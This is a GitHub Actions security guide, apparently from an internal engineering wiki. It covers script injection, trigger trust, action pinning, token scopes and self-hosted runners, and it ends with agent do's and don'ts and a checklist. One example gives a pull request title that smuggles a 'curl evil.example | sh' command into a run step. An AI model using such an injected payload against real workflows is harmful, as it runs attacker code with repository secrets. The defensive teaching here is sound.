# GitHub Actions Security (Tier 3)

> **Tier 3** | Source: GitHub Docs, GitHub Security Lab, OpenSSF Scorecard, zizmor | Authority: working | Derives From: SWEBOK KA13, OWASP A01, A03, A08

## Summary

Anyone who can open an issue or a pull request can supply text, and sometimes code, to a workflow. This page covers how that input becomes execution, and how to limit what a compromised step can reach. Scorecard rates dangerous workflows Critical, broad token permissions High, and unpinned dependencies Medium.

## Key Concepts

### Script injection

`${{ }}` is replaced before the shell starts. Quotes in the script do not help.

```yaml
# Wrong: a title of  "; curl evil.example | sh; "  runs
- run: ./check.sh "${{ github.event.pull_request.title }}"

# Right: the shell sees data
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: ./check.sh "$PR_TITLE"
```

Untrusted: titles, bodies, comments, reviews, commit messages, author names and emails, page names, `github.head_ref`, and `pull_request.head.*` names. A branch name can hold a working payload. `inputs.*` and step outputs are untrusted if a caller or an earlier step took them from such a field.

The simple rule is no `${{ }}` in `run:` at all. The `script:` input of `actions/github-script` is the same sink. An action that evaluates its input as a template can also be injected through `with:`.

### Triggers

| Trigger | Trust | Rule |
|---------|-------|------|
| `pull_request` from a fork | Read-only token, no other secrets | The default for building and testing |
| `pull_request_target` | Base repository's token and secrets | Labels and comments only. Never run the pull request's code |
| `workflow_run` | Can hold secrets and a write token, even if the first workflow could not | Treat downloaded artifacts as untrusted data |
| `issue_comment` | Privileged, and anyone may comment | Same rules as `pull_request_target` |

Running includes `make test`, `npm install`, and any configuration the code brings with it. Fetching it with `git fetch`, `gh pr checkout`, or an artifact is the same risk as `actions/checkout`.

Two platform defaults help, and neither replaces the rule. Checkout v7 refuses fork code under `pull_request_target` and `workflow_run`. GitHub blocks `pull_request_target` by policy in public repositories, but not in private or internal ones.

To combine untrusted code with a privileged action, split it. Build under `pull_request`, upload a result, and let a `workflow_run` workflow validate and use the result as data.

### Dependencies

| Repository | Actions | Reusable workflows |
|------------|---------|--------------------|
| Has `.github/workflows/actions.lock` | Locked, including transitive actions. Update with `gh actions-lock`, never by hand | Full SHA in `uses:` |
| Has no lockfile | Full SHA with a version comment | Full SHA in `uses:` |

A SHA pin does not cover the actions that an action itself uses. A SHA must come from the action's own repository, because a commit in a fork also resolves. Pinning freezes versions, so let Dependabot or Renovate update them. Read the source of a new action before adding it.

### Credentials

- **Token**: `permissions: {}` at the top, then named scopes per job.
- **Cloud and Vault**: OIDC, not stored long-lived secrets. The job needs `id-token: write`.
- **Deployments**: a GitHub Environment with required reviewers, holding its own secrets.
- **Checkout**: `persist-credentials: false`, unless a later step pushes.

### Self-hosted runners

A job can leave something behind for the next job. Self-hosted runners should almost never serve a public repository. In a private one, anyone who can fork it and open a pull request can run code on the machine and reach whatever its network reaches. Prefer ephemeral runners with clean storage.

## Agent Guidance

### Do

- Trace every `${{ }}` in the change to its source.
- Name the attacker in a finding: who controls the value, and what the token or secret allows.
- Give each secret to the one step that needs it, through `env:`.
- Suggest `CODEOWNERS` for `.github/workflows/`.

### Do Not

- Do not set `allow-unsafe-pr-checkout: true` without the owner's approval and a proof that the code is never executed.
- Do not use `permissions: write-all`, or `secrets: inherit` when named secrets will do.
- Do not trust `github.actor` as proof that a bot made the change.
- Do not write untrusted data to `GITHUB_ENV` or `GITHUB_PATH`.
- Do not silence a zizmor finding without a reason beside it.

## Checklist

- [ ] No `${{ }}` in `run:` or in a `github-script` body. Values go through `env:` and are quoted
- [ ] `permissions: {}` at the top, and each job lists only what it uses
- [ ] No privileged trigger runs, builds, or installs untrusted code. Artifacts from other workflows are treated as data
- [ ] Every action is locked or pinned to a full SHA. Every reusable workflow call is pinned to a full SHA
- [ ] `persist-credentials: false`, unless the job pushes
- [ ] Cloud access uses OIDC, and deployments use a protected environment
- [ ] No self-hosted runner accepts jobs from untrusted pull requests

## See Also

- wiki/tier1-sources/swebok-v4/ka13-security.md
- wiki/tier1-sources/owasp/a01-broken-access-control.md
- wiki/tier1-sources/owasp/a03-injection.md
- wiki/tier1-sources/owasp/a08-software-integrity-failures.md
- wiki/tier2-core/security-practices/threat-modeling.md
- wiki/tier3-working/github-actions/overview.md
- wiki/tier3-working/github-actions/tooling.md
- wiki/tier3-working/checklists/security-review.md

## Source

Summaries in `references/github-actions/github-docs.md`, `untrusted-input.md`, `scorecard.md`, and `zizmor.md`, captured 2026-12-21. The Environments and OIDC advice also follows `references/github-actions/field-notes.md`. The rule of no `${{ }}` in `run:`, the treatment of step outputs, and the `id-token: write` note are not quoted from those sources.
